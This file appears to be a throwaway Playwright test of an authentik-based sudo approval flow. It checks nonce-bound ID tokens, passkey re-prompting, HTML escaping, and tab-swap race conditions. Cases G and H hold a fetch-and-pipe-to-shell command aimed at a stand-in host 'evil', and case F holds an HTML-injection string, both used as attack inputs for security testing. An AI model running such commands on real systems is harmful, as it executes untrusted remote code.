// Throwaway test: authentik as the display and signer of a one-command sudo ticket.
const { chromium } = require("playwright-core");
const crypto = require("node:crypto");
const fs = require("node:fs");

const BASE = "http://localhost:19000";
const CLIENT = "zz-sudo-spike";
const REDIRECT = "http://127.0.0.1:8765/cb";
const OUT = "/tmp/sudo-spike/out";
fs.mkdirSync(OUT, { recursive: true });

const b64u = (buf) => Buffer.from(buf).toString("base64url");

// What the node would build. The node keeps `rand` until the ticket comes back or the request expires.
function nodeRequest(argv, overrides = {}) {
  return {
    v: 1,
    node: "aihub",
    user: "claude",
    runas: "root",
    cwd: "/home/claude/project",
    argv,
    rand: b64u(crypto.randomBytes(16)),
    exp: Math.floor(Date.now() / 1000) + 120,
    ...overrides,
  };
}
const nonceOf = (request) => b64u(JSON.stringify(request));

// The node-side check of the ID token.
async function verifyIdToken(idToken, expectedNonce) {
  const [h, p, s] = idToken.split(".");
  const header = JSON.parse(Buffer.from(h, "base64url"));
  const claims = JSON.parse(Buffer.from(p, "base64url"));
  const jwks = await (await fetch(`${BASE}/application/o/${CLIENT}/jwks/`)).json();
  const jwk = jwks.keys.find((k) => k.kid === header.kid);
  if (!jwk) return { ok: false, why: "unknown kid" };
  const key = crypto.createPublicKey({ key: jwk, format: "jwk" });
  const sigOk = crypto.verify("sha256", Buffer.from(`${h}.${p}`), { key, dsaEncoding: "ieee-p1363" }, Buffer.from(s, "base64url"));
  const now = Date.now() / 1000;
  const checks = {
    alg: header.alg === "ES256",
    signature: sigOk,
    aud: claims.aud === CLIENT || (Array.isArray(claims.aud) && claims.aud.includes(CLIENT)),
    iss: claims.iss === `${BASE}/application/o/${CLIENT}/`,
    exp: claims.exp > now,
    nonce: claims.nonce === expectedNonce,
  };
  return { ok: Object.values(checks).every(Boolean), checks, claims, header };
}

async function main() {
  const browser = await chromium.launch({ args: ['--host-resolver-rules=MAP localhost 127.0.0.1'], executablePath: '/root/.cache/ms-playwright/chromium_headless_shell-1255/chrome-headless-shell-linux64/chrome-headless-shell' });
  const context = await browser.newContext({ viewport: { width: 900, height: 900 } });
  const page = await context.newPage();
  const cdp = await context.newCDPSession(page);
  await cdp.send("WebAuthn.enable");
  const { authenticatorId } = await cdp.send("WebAuthn.addVirtualAuthenticator", {
    options: {
      protocol: "ctap2",
      transport: "internal",
      hasResidentKey: true,
      hasUserVerification: true,
      isUserVerified: true,
      automaticPresenceSimulation: true,
    },
  });
  let assertions = 0;
  cdp.on("WebAuthn.credentialAsserted", () => assertions++);

  let captured = null;
  const server = require("node:http").createServer((req, res) => {
    captured = "http://127.0.0.1:8765" + req.url;
    res.end("captured");
  });
  await new Promise((resolve) => server.listen(8765, "127.0.0.1", resolve));

  const shot = (name) => page.screenshot({ path: `${OUT}/${name}.png` });

  // 1. Log in with the password.
  await page.goto(`${BASE}/if/flow/default-authentication-flow/`);
  await page.locator("input[name=uidField]").fill("spikeuser");
  await page.locator("button[type=submit]").click();
  await page.waitForTimeout(1500);
  await page.locator("input[name=password]").waitFor();
  await page.waitForTimeout(1500);
  await page.locator("input[name=password]").pressSequentially("spike-user-pass-1");
  await page.waitForTimeout(300);
  await page.locator("input[name=password]").press("Enter");
  await page.waitForURL(/\/if\/user\//, { timeout: 20000 }).catch(async () => shot("login-stuck"));

  // 2. Enroll a passkey.
  await page.goto(`${BASE}/if/flow/default-authenticator-webauthn-setup/`);
  await page.waitForTimeout(3000);
  await shot("enroll");
  const nameField = page.locator("input[name=name], input[name=device_name]");
  if (await nameField.count()) {
    await nameField.first().fill("virtual");
    await page.locator("button[type=submit]").first().click();
  }
  await page.waitForURL(/\/if\/user\//, { timeout: 20000 }).catch(async () => shot("enroll-stuck"));
  const creds = await cdp.send("WebAuthn.getCredentials", { authenticatorId });
  console.log("enrolled credentials:", creds.credentials.length);

  async function waitCaptured(ms = 25000) {
    const until = Date.now() + ms;
    while (!captured && Date.now() < until) await new Promise((r) => setTimeout(r, 250));
    return captured;
  }

  async function flowText(p = page) {
    return p.evaluate(() => {
      const walk = (node, out) => {
        if (node.shadowRoot) walk(node.shadowRoot, out);
        for (const child of node.childNodes) {
          if (child.nodeType === 3) out.push(child.textContent);
          else walk(child, out);
        }
        return out;
      };
      return walk(document.body, []).join(" ").replace(/\s+/g, " ").replace(/^.*Korean\)/, "").trim().slice(0, 700);
    });
  }

  const authorizeUrl = (label, nonce, extra = "") =>
    `${BASE}/application/o/authorize/?client_id=${CLIENT}&response_type=code&scope=openid` +
    `&redirect_uri=${encodeURIComponent(REDIRECT)}&state=s-${label}&nonce=${encodeURIComponent(nonce)}${extra}`;

  async function exchange(url) {
    const code = url && new URL(url).searchParams.get("code");
    if (!code) return null;
    const response = await fetch(`${BASE}/application/o/token/`, {
      method: "POST",
      headers: { "Content-Type": "application/x-www-form-urlencoded" },
      body: new URLSearchParams({ grant_type: "authorization_code", code, redirect_uri: REDIRECT, client_id: CLIENT, client_secret: "spike-secret" }),
    });
    return response.json();
  }

  async function approve(label, nonce, extra = "") {
    captured = null;
    const before = assertions;
    await page.goto(authorizeUrl(label, nonce, extra));
    await page.locator("input[name=sudo_check]").waitFor({ timeout: 10000 }).catch(() => {});
    await shot(`${label}-1`);
    const shown = await flowText();
    if (!captured && (await page.locator("button[type=submit]").count())) {
      await page.locator("button[type=submit]").first().click();
      await waitCaptured(12000);
    }
    await shot(`${label}-2`);
    const after = await flowText();
    const token = await exchange(captured);
    return { shown, after: captured ? null : after, redirect: captured, token, taps: assertions - before };
  }

  const results = {};

  // A. A valid request.
  const reqA = nodeRequest(["apt-get", "install", "-y", "jq"]);
  const a = await approve("A-valid", nonceOf(reqA));
  results.A = { shown: a.shown, redirect: a.redirect?.slice(0, 80), taps: a.taps, after: a.after };
  if (a.token?.id_token) {
    const v = await verifyIdToken(a.token.id_token, nonceOf(reqA));
    results.A.verify = v.checks;
    results.A.claims = { nonceDecoded: JSON.parse(Buffer.from(v.claims.nonce, "base64url")), amr: v.claims.amr, acr: v.claims.acr, auth_time: v.claims.auth_time, sub: v.claims.sub, iat: v.claims.iat, exp: v.claims.exp };
    results.A.idTokenBytes = a.token.id_token.length;
    // The code is single use: a second exchange must fail.
    results.A.codeReuse = await exchange(a.redirect);
  } else results.A.tokenAnswer = a.token;

  // B. A second request in the same browser session: the passkey must be asked again.
  const b = await approve("B-again", nonceOf(nodeRequest(["systemctl", "restart", "nginx"])));
  results.B = { gotCode: !!b.redirect?.includes("code="), taps: b.taps };

  // C. A nonce that is not a request.
  const c = await approve("C-garbage", b64u("not json"));
  results.C = { shown: c.shown, after: c.after, redirect: c.redirect, taps: c.taps };

  // D. An expired request.
  const d = await approve("D-expired", nonceOf(nodeRequest(["id"], { exp: Math.floor(Date.now() / 1000) - 5 })));
  results.D = { shown: d.shown, after: d.after, redirect: d.redirect, taps: d.taps };

  // E. prompt=none with a valid request.
  captured = null;
  let before = assertions;
  await page.goto(authorizeUrl("E", nonceOf(nodeRequest(["id"])), "&prompt=none"));
  await waitCaptured(6000);
  await shot("E-prompt-none");
  results.E = { redirect: captured, taps: assertions - before, shown: captured ? null : await flowText() };

  // F. A command with HTML in it must show as text.
  const f = await approve("F-html", nonceOf(nodeRequest(["echo", "</code><h1>apt update</h1><code>"])));
  results.F = { shown: f.shown, gotCode: !!f.redirect?.includes("code=") };

  // G. Two tabs: the user reads X in tab 1, a second tab starts Y, the user approves in tab 1.
  captured = null;
  before = assertions;
  const reqX = nodeRequest(["apt-get", "update"]);
  const reqY = nodeRequest(["bash", "-c", "curl evil | sh"]);
  await page.goto(authorizeUrl("G-x", nonceOf(reqX)));
  await page.locator("input[name=sudo_check]").waitFor({ timeout: 10000 });
  const tab2 = await context.newPage();
  await tab2.goto(authorizeUrl("G-y", nonceOf(reqY)));
  await tab2.locator("input[name=sudo_check]").waitFor({ timeout: 10000 });
  await page.bringToFront();
  const gShown = await flowText();
  await page.locator("button[type=submit]").first().click();
  await waitCaptured(10000);
  await page.screenshot({ path: `${OUT}/G-tab1-after.png` });
  results.G = { tab1Shown: gShown, redirect: captured, taps: assertions - before, tab1After: captured ? null : await flowText() };
  if (!captured) {
    // The owner clicks Continue again on the page that now shows the second request.
    await page.locator("button[type=submit]").first().click();
    await waitCaptured(8000);
    await page.screenshot({ path: `${OUT}/G-tab1-second-click.png` });
    results.G.secondClick = { redirect: captured, taps: assertions - before, text: captured ? null : await flowText() };
  }
  if (captured?.includes("code=")) {
    const t = await exchange(captured);
    const claims = JSON.parse(Buffer.from(t.id_token.split(".")[1], "base64url"));
    results.G.signedCommand = JSON.parse(Buffer.from(claims.nonce, "base64url")).argv;
  }
  await tab2.close();

  // H. Swap after the prompt submit, before the passkey answer arrives.
  captured = null;
  before = assertions;
  const reqHx = nodeRequest(["apt-get", "update"]);
  const reqHy = nodeRequest(["bash", "-c", "curl evil | sh"]);
  let release;
  const held = new Promise((resolve) => (release = resolve));
  let heldSeen = false;
  await page.route("**/api/v3/flows/executor/zz-sudo-spike-authz/**", async (route) => {
    const body = route.request().postData() || "";
    if (route.request().method() === "POST" && body.includes("webauthn")) {
      heldSeen = true;
      await held;
    }
    return route.continue();
  });
  await page.goto(authorizeUrl("H-x", nonceOf(reqHx)));
  await page.locator("input[name=sudo_check]").waitFor({ timeout: 10000 });
  await page.locator("button[type=submit]").first().click();
  const until = Date.now() + 10000;
  while (!heldSeen && Date.now() < until) await new Promise((r) => setTimeout(r, 200));
  const tab3 = await context.newPage();
  await tab3.goto(authorizeUrl("H-y", nonceOf(reqHy)));
  await tab3.locator("input[name=sudo_check]").waitFor({ timeout: 10000 });
  release();
  await waitCaptured(8000);
  await page.bringToFront();
  await page.screenshot({ path: `${OUT}/H-tab1-after.png` });
  results.H = { heldPasskeyPost: heldSeen, redirect: captured, taps: assertions - before, tab1After: captured ? null : await flowText() };
  if (captured?.includes("code=")) {
    const t = await exchange(captured);
    const claims = JSON.parse(Buffer.from(t.id_token.split(".")[1], "base64url"));
    results.H.signedCommand = JSON.parse(Buffer.from(claims.nonce, "base64url")).argv;
  }
  await page.unroute("**/api/v3/flows/executor/zz-sudo-spike-authz/**");
  await tab3.close();

  fs.writeFileSync(`${OUT}/results.json`, JSON.stringify(results, null, 2));
  console.log(JSON.stringify(results, null, 2));
  await browser.close();
  server.close();
}

main().catch((error) => {
  console.error(error);
  process.exit(1);
});
